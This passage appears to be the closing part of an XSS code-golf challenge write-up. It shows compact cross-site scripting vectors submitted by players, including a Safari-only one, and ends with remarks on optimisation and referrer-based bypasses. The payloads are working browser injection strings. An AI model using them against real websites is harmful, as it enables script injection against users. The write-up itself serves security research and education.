aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa/index3/?xss='tabindex=0+id=x+on
    <script>focus='location=[all[56].src.slice(4073),"%26xss=\47onanimationcut=alert(URL)+%26css=p{animation:x}@keyframes
    +x{"]#x
```
We decided, that we should also count his extra payload. So he didn't win the shortest vector but for sure an award for creativity. Very very cool idea! :D

### Gábor Molnár

```html
'onwebkittransitionend=oncut=`<script>`?alert(URL):location=[`index3/index2.php`,all[59].src,URL]+style=transition:1+id=x+tabindex=0#x
```

This one is only 134 bytes and it works on Safari. First we were like "Aaah, could be valid" but then we realized, that Safari is not explicitly mentioned in the rules. Anyway - special prize it is! 

Notice the difference to Pepe's vector? That's what makes WebKit so special. The tiny details that have this engine drift further and further away from Blink. 

### Other Cool Ideas

We same many interesting attempts to grab the crown. Hiding payload in the `username:password` part of the URL, the path, sub-domains and many more. And some people even sneaked in fake vectors that looked so real, we first believed them to be valid. That deserves congratulations too - that's the spirit! :D

We forgot some cool idea to be mentioned? Please file a pull request, we're happy to edit it in!

## Closing Notes

This was another hopefully fun and exciting challenge. 

And again it showed, that after some time and optimization, almost all attack vectors become identical - a perfect sign that the maximum _eeerm_ minimum has been reached. The tricks used to optimize the vectors were again insane, especially the array arithmetics that assign to location inside ES6 template strings. 

And in addition, no one really fell too much for our nasty attempt to do something character-wasting on `index2.php`. Are referrer-based bypasses so common? Apparently! :D 

We had tons of fun this year as usual and spent long hours just staring at the log files in pure amazement. And if no one objects, we will make another challenge in late 2016. Stay tuned, thanks for playing and have a great year everyone!